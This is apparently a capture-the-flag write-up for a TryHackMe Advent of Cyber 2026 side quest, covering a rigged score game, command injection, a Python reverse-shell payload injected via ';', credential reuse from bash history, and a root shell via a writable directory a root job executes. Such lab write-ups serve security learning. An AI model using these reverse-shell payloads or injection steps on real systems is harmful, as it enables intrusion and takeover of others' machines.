---
draft: false
title: The Unwinnable Game
ctf: TryHackMe Advent Of Cyber Side Quest 1
platform: TryHackMe
date: 2026-12-06
image: https://cdn-images.tryhackme.com/room-icons/6093e17fa004d20049b6933e-1796019603930
description: The first sidequest of the thm aoc 2026
ctf_link: https://tryhackme.com/room/sq1-the-unwinnable-game-se4d
difficulty: easy
---

This is a writeup for the first side quest challenge of the tryhackme advent of cyber 2026!

# First Flag

First things first, lets run a basic nmap scan on the machine:

```
~ ❯ nmap -sV -sC 10.81.140.174
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-06 11:15 +0100
Nmap scan report for 10.81.140.174
Host is up (0.020s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT STATE SERVICE VERSION
22/tcp open ssh OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
| 256 9a:60:32:a0:0c:78:fb:0c:d1:db:1a:69:4d:8a:60:ed (ECDSA)
|\_ 256 a9:4d:70:90:2f:40:bc:5b:02:88:a7:c2:50:bc:dd:3c (ED25519)
31337/tcp open http Werkzeug httpd 3.1.9 (Python 3.12.3)
|\_http-server-header: Werkzeug/3.1.9 Python/3.12.3
|\_http-title: Cypher Creek Ransom Portal
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.81 seconds
```

By looking at the result, I saw a service running on port 31337. By looking on google what it was, I saw that it was a python module to run websites. So I opened it in http://IP:31337 and saw a mini game!

![Cypher Creek ransom portal](/img/writeups/yetiransomportal.png)

The first thing I did was try to play this little game where you need to click on the yeti before it disappeard. But it is obviously rigged, I couldn't score more than 4.

I opened burp suite in the hope of repeating the request sent at the end of the minigame (in `/api/score`) with a big score but there is a signature parameter. So obviously when I sent the request, I got a `signature invalid` response.

By looking at the source code, I saw the link of two js files, one for the game and one named "sha256.js", which is interesting since I need a signature to repeat the request.

Inside the `game.js` file, I saw the function called when a game finishes:

```js
async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  const data = await res.json();
  const resultEl = document.getElementById("result-message");
  if (data.won) {
    resultEl.textContent = data.message + " Redirecting to the vault...";
    setTimeout(() => {
      window.location.href = "/vault";
    }, 1200);
  } else if (data.ok) {
    resultEl.textContent = "Not this time. Nobody beats the Yeti's game.";
  } else {
    resultEl.textContent = "Error: " + data.error;
  }
}
```

Basically, this function generates a secret hash for the signature based on the score and a secret that I don't have access to, and send the request to `/api/score` to see if I validate the minigame.

So I called this function in the browser's console with a score of 10000 and bingo, I got the first flag!

![Yeti game beaten successfully](/img/writeups/beatedyetisgame.png)

# Second Flag

By beating the minigame, I have access to the vault and can decrypt all the files, but most importantly,
the field to input files to decode is vulnerable to code injection, I can write my commands and the system executes it!

By looking around with some ls, I find a `user.txt` file and with that, I got my second flag!

# Third Flag

Okay, now's the time to get a reverse shell, I go to my favorite website, aka revshells.com and get the python3 #2 payload:

```
;python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("MY_IP",9001));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'
```

And by setting up a listener on the attackbox, I get a connection to the machine as the user relay!

By listing all the user's files, I saw a .bash_history, by looking at it, I saw a suspicious directory in /opt called cypher-stream

```
relay@tryhackme-2404:~$ ls -a
.   .bash_history  .bashrc  .profile   user.txt
..  .bash_logout   .cache   relay-app  venv
relay@tryhackme-2404:~$ cat .bash_history
whoami
ls -al
cd ..
ls -al
cat user.txt
cd /opt
ls -al
cd cypher-stream
ls -al
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
```

By going to this directory, I found a file called `flag_enum.txt`!
And with that, my third flag!

# Fourth Flag

Again, with the bash history, there is `su operator` just after running the script keygen.py. By doing the same thing, I get a key that I try to use to switch to the operator user as a password and got access to the operator user! And by switching to its home directory, I got the operator's flag!

```
relay@tryhackme-2404:/opt/cypher-stream$ ./keygen.py
88986b5ea2e6d9c5
relay@tryhackme-2404:/opt/cypher-stream$ su operator
Password:
operator@tryhackme-2404:/opt/cypher-stream$ cd /home/operator/
operator@tryhackme-2404:~$ ls
README	maintenance  operator.txt
operator@tryhackme-2404:~$ cat operator.txt
THM{same_recipe_every_time}
```

# Last Flag

When I was looking in `/opt/cypher-stream`, I saw an interesting script which was running all files dropped in operator/maintenance, also, the README in the operator home told me the same thing, I can place files in the directory and they will be executed as root!
So I created a basic bash file with my reverse shell in it :

```sh
#!/bin/sh
sh -i >& /dev/tcp/MY_IP/4444 0>&1
```

and set up a listener on another terminal and just like that, got root access on the machine and the last flag located in `/root/root.txt`!
